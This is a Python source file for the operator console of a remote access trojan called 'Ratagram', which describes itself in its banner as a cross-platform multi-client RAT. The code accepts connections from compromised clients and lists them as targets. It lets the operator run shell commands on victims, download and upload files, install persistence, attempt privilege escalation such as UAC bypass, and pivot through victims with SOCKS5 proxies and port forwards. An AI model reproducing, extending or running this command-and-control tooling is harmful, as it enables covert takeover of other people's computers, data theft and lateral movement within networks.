"""Ratagram operator console.

Configuration from the environment:

    RATAGRAM_BIND   address to listen on   (default 127.0.0.1)
    RATAGRAM_PORT   port to listen on      (default 4444)
    RATAGRAM_TOKEN  shared secret          (default empty = no authentication)
"""

import hmac
import os
import socket
import sys
import threading
from contextlib import suppress

import ratagram_pivot
import ratagram_tls
from ratagram_common import (
    ProtocolError,
    recv_file,
    recv_msg,
    safe_name,
    send_msg,
    stream_file,
)

BIND = os.environ.get("RATAGRAM_BIND", "127.0.0.1")
PORT = int(os.environ.get("RATAGRAM_PORT", "4444"))
TOKEN = os.environ.get("RATAGRAM_TOKEN", "")

HANDSHAKE_TIMEOUT = 15.0
ACCEPT_POLL = 1.0

# --------------------------------------------------------------------------- #
# Optional cosmetics. pystyle is no longer installed at import time and its
# absence is no longer fatal; the console degrades to plain text.
# --------------------------------------------------------------------------- #
try:
    from pystyle import Center, Colorate, Colors

    _STYLED = True
except Exception:  # ImportError, or a broken pystyle install
    _STYLED = False


def tint(text, gradient=None):
    if not _STYLED:
        return text
    palette = {
        "green_to_yellow": Colors.green_to_yellow,
        "red_to_purple": Colors.red_to_purple,
    }.get(gradient)
    if palette is None:
        return text
    try:
        return Colorate.Vertical(palette, text, 2)
    except Exception:
        return text


def prompt(text):
    if not _STYLED:
        return text
    try:
        return Colors.yellow + text
    except Exception:
        return text


BANNER = r"""
*********************************************************************
*      ____  _                           _____         _______      *
*     |  _ \| |                         |  __ \     /\|__   __|     *
*     | |_) | | __ _ _______ _ __ ______| |__) |   /  \  | |        *
*     |  _ <| |/ _` |_  / _ \ '__|______|  _  /   / /\ \ | |        *
*     | |_) | | (_| |/ /  __/ |         | | \ \  / ____ \| |        *
*     |____/|_|\__,_/___\___|_|         |_|  \_\/_/    \_\_|        *
*                  CROSS PLATFORM MULTI CLIENTS RAT                 *
*********************************************************************
"""

SERVER_HELP = """
        ****  SERVER COMMANDS MAIN MENU ****

   targets              ---> Display connected clients
   session <n>          ---> Open a shell on client <n>
   exit                 ---> Terminate the server
"""

SHELL_HELP = """
        ****  SHELL COMMANDS MAIN MENU ****

   <anything else>      ---> Run it in a shell on the client
   cd <dir> / cd ..      ---> Change the client's working directory
   download <remote>    ---> Download a file from the client
   upload <local> [remote] ---> Upload a file to the client
   persist [method]     ---> Install persistence (status|uninstall)
   privesc [check]      ---> Enumerate privileges (uac|token to elevate)
   pivot socks [port]   ---> SOCKS5 proxy through this client
   pivot forward <lport> <host> <rport>  ---> Fixed port forward
   pivot stop | status  ---> Manage tunnels
   help                 ---> This menu
   q                    ---> Back to the server menu
   kill                 ---> Permanently terminate the client
"""


# --------------------------------------------------------------------------- #
# Session registry
# --------------------------------------------------------------------------- #
class Session:
    """One connected client."""

    _counter = 0
    _counter_lock = threading.Lock()

    def __init__(self, sock, addr, info):
        self.sock = sock
        self.addr = addr
        self.info = info
        self.client_id = str(info.get("id") or "")
        self.closed = False
        self.pivot_hub = None
        self.frontends = []
        with Session._counter_lock:
            Session._counter += 1
            self.uid = Session._counter

    def field(self, name, default="unknown"):
        value = self.info.get(name)
        return str(value) if value not in (None, "") else default

    def close(self):
        self.closed = True
        # Tear tunnels down with the session, or listeners outlive their client.
        for frontend in self.frontends:
            frontend.stop()
        self.frontends = []
        if self.pivot_hub is not None:
            self.pivot_hub.close()
            self.pivot_hub = None
        with suppress(OSError):
            self.sock.close()


_sessions = []
_sessions_lock = threading.Lock()
stop_event = threading.Event()


def register(sock, addr, info):
    """Add a session, replacing any stale entry advertising the same client id.

    The old code keyed this on source IP and never removed entries, so one
    `kill` permanently blacklisted that address and every host behind the same
    NAT collided.
    """
    client_id = str(info.get("id") or "")
    with _sessions_lock:
        stale = [s for s in _sessions if client_id and s.client_id == client_id]
        for old in stale:
            _sessions.remove(old)
            old.close()
        session = Session(sock, addr, info)
        _sessions.append(session)
        return session


def unregister(session):
    with _sessions_lock:
        if session in _sessions:
            _sessions.remove(session)
    session.close()


def snapshot():
    with _sessions_lock:
        return list(_sessions)


def find_by_client_id(client_id):
    if not client_id:
        return None
    for session in snapshot():
        if session.client_id == client_id:
            return session
    return None


# --------------------------------------------------------------------------- #
# Accept loop
# --------------------------------------------------------------------------- #
def accept_loop(server, tls_context=None):
    while not stop_event.is_set():
        try:
            sock, addr = server.accept()
        except socket.timeout:
            continue
        except OSError:
            break
        # Handshake on its own thread. A single-threaded loop let one silent
        # peer block every other client for the whole handshake timeout, and a
        # pivot stream must not queue behind the command channel.
        threading.Thread(
            target=handle_connection, args=(sock, addr, tls_context), daemon=True
        ).start()


def handle_connection(sock, addr, tls_context=None):
    """Authenticate one connection, then route it by role."""
    try:
        sock.settimeout(HANDSHAKE_TIMEOUT)
        if tls_context is not None:
            sock = tls_context.wrap_socket(sock, server_side=True)
        info = recv_msg(sock)
        if not isinstance(info, dict):
            raise ProtocolError("handshake is not an object")
        if TOKEN and not hmac.compare_digest(str(info.get("token", "")), TOKEN):
            with suppress(Exception):
                send_msg(sock, {"type": "error", "text": "authentication failed"})
            raise ProtocolError("bad token from %s" % (addr[0],))
        sock.settimeout(None)
    except (ProtocolError, OSError) as exc:
        # One bad greeting must never kill the listener.
        with suppress(OSError):
            sock.close()
        if not stop_event.is_set():
            print(tint("\n[!] rejected connection from %s: %s" % (addr[0], exc)))
        return

    role = str(info.get("role") or "client")
    if role == ratagram_pivot.ROLE_PIVOT:
        attach_pivot_control(info, sock, addr)
        return
    if role == ratagram_pivot.ROLE_STREAM:
        deliver_pivot_stream(info, sock, addr)
        return

    session = register(sock, addr, info)
    print(
        tint(
            "\n[+] %s@%s (%s:%s) connected as session %d"
            % (session.field("user"), session.field("host"), addr[0], addr[1], session.uid)
        )
    )
    print("[*] Server Command (type help): ", end="", flush=True)


def attach_pivot_control(info, sock, addr):
    session = find_by_client_id(str(info.get("id") or ""))
    if session is None or session.pivot_hub is None:
        with suppress(OSError):
            sock.close()
        print(tint("\n[!] pivot control from unknown client (%s:%s)" % (addr[0], addr[1])))
        return
    session.pivot_hub.attach_control(sock)


def deliver_pivot_stream(info, sock, addr):
    session = find_by_client_id(str(info.get("id") or ""))
    if session is None or session.pivot_hub is None:
        with suppress(OSError):
            sock.close()
        return
    if not session.pivot_hub.deliver_stream(info.get("sid"), sock):
        with suppress(OSError):
            sock.close()
        print(tint("\n[!] stray pivot stream sid=%r from %s" % (info.get("sid"), addr[0])))


# --------------------------------------------------------------------------- #
# Display
# --------------------------------------------------------------------------- #
def list_clients():
    sessions = snapshot()
    print("\n" + "-" * 96)
    print(
        "{:<6}| {:<20}| {:<19}| {:<16}| {}".format(
            "ID", "HOSTNAME", "MAC ADDRESS", "USERNAME", "ADDRESS"
        )
    )
    print("-" * 96)
    if not sessions:
        print("(no clients connected)")
    for session in sessions:
        print(
            "{:<6}| {:<20}| {:<19}| {:<16}| {}:{}".format(
                session.uid,
                session.field("host"),
                session.field("mac"),
                session.field("user"),
                session.addr[0],
                session.addr[1],
            )
        )
    print("-" * 96)


def find_session(number):
    for session in snapshot():
        if session.uid == number:
            return session
    return None


# --------------------------------------------------------------------------- #
# Interactive shell
# --------------------------------------------------------------------------- #
def read_reply(session):
    reply = recv_msg(session.sock)
    if reply is None:
        raise ProtocolError("client disconnected")
    if not isinstance(reply, dict):
        raise ProtocolError("malformed reply")
    return reply


def handle_pivot_command(session, remainder):
    """Start or stop an operator-side tunnel for this session."""
    parts = remainder.split()
    sub = parts[0] if parts else "socks"

    if sub == "stop":
        for frontend in session.frontends:
            frontend.stop()
        session.frontends = []
        with suppress(OSError):
            send_msg(session.sock, {"cmd": "pivot", "action": "stop"})
        if session.pivot_hub is not None:
            session.pivot_hub.close()
            session.pivot_hub = None
        print("[*] pivot stopped")
        return

    if sub == "status":
        if not session.frontends:
            print("[*] no pivots running")
        for frontend in session.frontends:
            print("  %-8s %s" % (frontend.label, frontend.address))
        return

    # Create the hub before asking the client, so its control channel has
    # somewhere to attach the moment it arrives.
    if session.pivot_hub is None or not session.pivot_hub.connected:
        session.pivot_hub = ratagram_pivot.PivotHub(session.client_id, log=print)
        send_msg(session.sock, {"cmd": "pivot", "action": "start"})
        reply = read_reply(session)
        if reply.get("type") == "error":
            print("[!] %s" % (reply.get("text") or "client refused pivot"))
            return
        if not session.pivot_hub.wait_control(ratagram_pivot.CONTROL_WAIT):
            print("[!] client did not open a pivot control channel")
            return

    try:
        if sub == "socks":
            port = int(parts[1]) if len(parts) > 1 else ratagram_pivot.DEFAULT_SOCKS_PORT
            frontend = ratagram_pivot.Socks5Frontend(session.pivot_hub, port=port, log=print)
        elif sub == "forward":
            if len(parts) < 4:
                print("[!] usage: pivot forward <local-port> <host> <remote-port>")
                return
            frontend = ratagram_pivot.ForwardFrontend(
                session.pivot_hub, int(parts[1]), parts[2], int(parts[3]), log=print
            )
        else:
            print("[!] usage: pivot [socks [port] | forward <lport> <host> <rport> | stop | status]")
            return
    except (OSError, ValueError) as exc:
        print("[!] cannot start pivot listener: %s" % exc)
        return

    frontend.start()
    session.frontends.append(frontend)
    print(tint("[+] %s listening on %s" % (frontend.label, frontend.address)))
    if sub == "socks":
        print("    point tools at socks5h://%s" % frontend.address)


def interact(session):
    print(tint("\n[*] Session %d: %s@%s" % (session.uid, session.field("user"), session.field("host"))))
    while True:
        try:
            line = input(prompt("\n[*] Shell@%s " % session.field("host")))
        except (EOFError, KeyboardInterrupt):
            print()
            return
        line = line.strip()
        if not line:
            continue

        verb, _, remainder = line.partition(" ")
        remainder = remainder.strip()

        if line in ("q", "quit", "back", "exit"):
            return

        if verb == "help":
            # Answered locally. The old code sent `help` to the client and then
            # printed the menu without reading the reply, which left one
            # unread response in the socket and shifted every later command.
            print(tint(SHELL_HELP, "red_to_purple"))
            continue

        try:
            if line == "kill":
                with suppress(OSError):
                    send_msg(session.sock, {"cmd": "kill"})
                unregister(session)
                print(tint("[*] Session %d terminated." % session.uid))
                return

            if verb == "download":
                if not remainder:
                    print("[!] usage: download <remote-path>")
                    continue
                send_msg(session.sock, {"cmd": "download", "path": remainder})
                reply = read_reply(session)
                if reply.get("type") != "file":
                    print(reply.get("text") or "[!] client reported an error")
                    continue
                name = safe_name(reply.get("name") or remainder)
                size = int(reply.get("size") or 0)
                saved = recv_file(session.sock, size, name)
                print("[+] saved %s (%d bytes)" % (saved, size))
                continue

            if verb == "upload":
                if not remainder:
                    print("[!] usage: upload <local-file> [remote-name]")
                    continue
                parts = remainder.split()
                local = parts[0]
                remote = parts[1] if len(parts) > 1 else os.path.basename(local)
                if not os.path.isfile(local):
                    print("[!] no such local file: %s" % local)
                    continue
                size = os.path.getsize(local)
                send_msg(
                    session.sock,
                    {"cmd": "upload", "name": remote, "size": size},
                )
                stream_file(session.sock, local, size)
                reply = read_reply(session)
                print(reply.get("text") or "[+] uploaded")
                continue

            if verb == "persist":
                parts = remainder.split()
                if parts and parts[0] in ("status", "uninstall"):
                    payload = {"cmd": "persist", "action": parts[0]}
                else:
                    payload = {"cmd": "persist", "action": "install",
                               "method": parts[0] if parts else "auto"}
                send_msg(session.sock, payload)
                reply = read_reply(session)
                print((reply.get("text") or "[!] no output").strip())
                continue

            if verb == "privesc":
                sub, _, arg = remainder.partition(" ")
                sub = sub or "check"
                arg = arg.strip()
                payload = {"cmd": "privesc", "action": sub}
                # Flags come before the payload: --method=<name> picks the
                # auto-elevate primitive, --no-verify skips the probe child.
                while arg.startswith("--"):
                    flag, _, arg = arg.partition(" ")
                    arg = arg.strip()
                    if flag.startswith("--method="):
                        payload["method"] = flag.split("=", 1)[1]
                    elif flag == "--no-verify":
                        payload["verify"] = False
                    else:
                        print("[!] unknown privesc flag %r" % flag)
                if arg:
                    payload["command"] = arg
                send_msg(session.sock, payload)
                reply = read_reply(session)
                print((reply.get("text") or "[!] no output").strip())
                continue

            if verb == "pivot":
                handle_pivot_command(session, remainder)
                continue

            send_msg(session.sock, {"cmd": "sh", "line": line})
            reply = read_reply(session)
            text = reply.get("text") or ""
            if text:
                sys.stdout.write(text if text.endswith("\n") else text + "\n")
            if reply.get("truncated"):
                print("[!] output was truncated by the client")

        except ProtocolError as exc:
            print(tint("\n[!] session %d lost: %s" % (session.uid, exc), "red_to_purple"))
            unregister(session)
            return
        except OSError as exc:
            print(tint("\n[!] socket error on session %d: %s" % (session.uid, exc), "red_to_purple"))
            unregister(session)
            return
        except ValueError as exc:
            print("[!] bad reply from client: %s" % exc)


# --------------------------------------------------------------------------- #
# Entry point
# --------------------------------------------------------------------------- #
def main():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        server.bind((BIND, PORT))
    except OSError as exc:
        print("[!] cannot bind %s:%d - %s" % (BIND, PORT, exc))
        return 1
    server.listen(16)
    server.settimeout(ACCEPT_POLL)

    if sys.stdout.isatty():  # do not emit clear codes into a pipe or log
        os.system("cls" if os.name == "nt" else "clear")
    print(tint(BANNER, "green_to_yellow"))
    print("[*] Listening on %s:%d" % (BIND, PORT))
    if not TOKEN:
        print(tint("[!] No RATAGRAM_TOKEN set: any client that reaches this port is trusted."))

    tls_context = None
    if ratagram_tls.enabled():
        try:
            fingerprint = ratagram_tls.ensure_cert()
            tls_context = ratagram_tls.server_context()
        except (ratagram_tls.TLSError, OSError) as exc:
            print("[!] TLS setup failed: %s" % exc)
            with suppress(OSError):
                server.close()
            return 1
        print("[*] TLS enabled (certificate %s)" % os.path.abspath(ratagram_tls.cert_path()))
        print("[*] client pin: RATAGRAM_TLS_PIN=%s" % fingerprint)

    thread = threading.Thread(target=accept_loop, args=(server, tls_context), daemon=True)
    thread.start()

    try:
        while True:
            try:
                command = input(tint("Server Command (type help): ", "green_to_yellow")).strip()
            except EOFError:
                break
            if not command:
                continue
            if command == "targets":
                list_clients()
            elif command == "help":
                print(tint(SERVER_HELP, "red_to_purple"))
            elif command.startswith("session"):
                arg = command[len("session"):].strip()
                if not arg:
                    print("[!] usage: session <n>  (see `targets`)")
                    continue
                try:
                    number = int(arg)
                except ValueError:
                    print("[!] session id must be a number")
                    continue
                session = find_session(number)
                if session is None:
                    print(tint("[!] no session with id %d" % number))
                    continue
                interact(session)
            elif command == "exit":
                break
            else:
                print("[!] unknown command: %s" % command)
    except KeyboardInterrupt:
        pass
    finally:
        stop_event.set()
        thread.join(timeout=5.0)
        for session in snapshot():
            unregister(session)
        with suppress(OSError):
            server.close()
        print(tint("\n[*] Server shutting down."))
    return 0


if __name__ == "__main__":
    sys.exit(main())
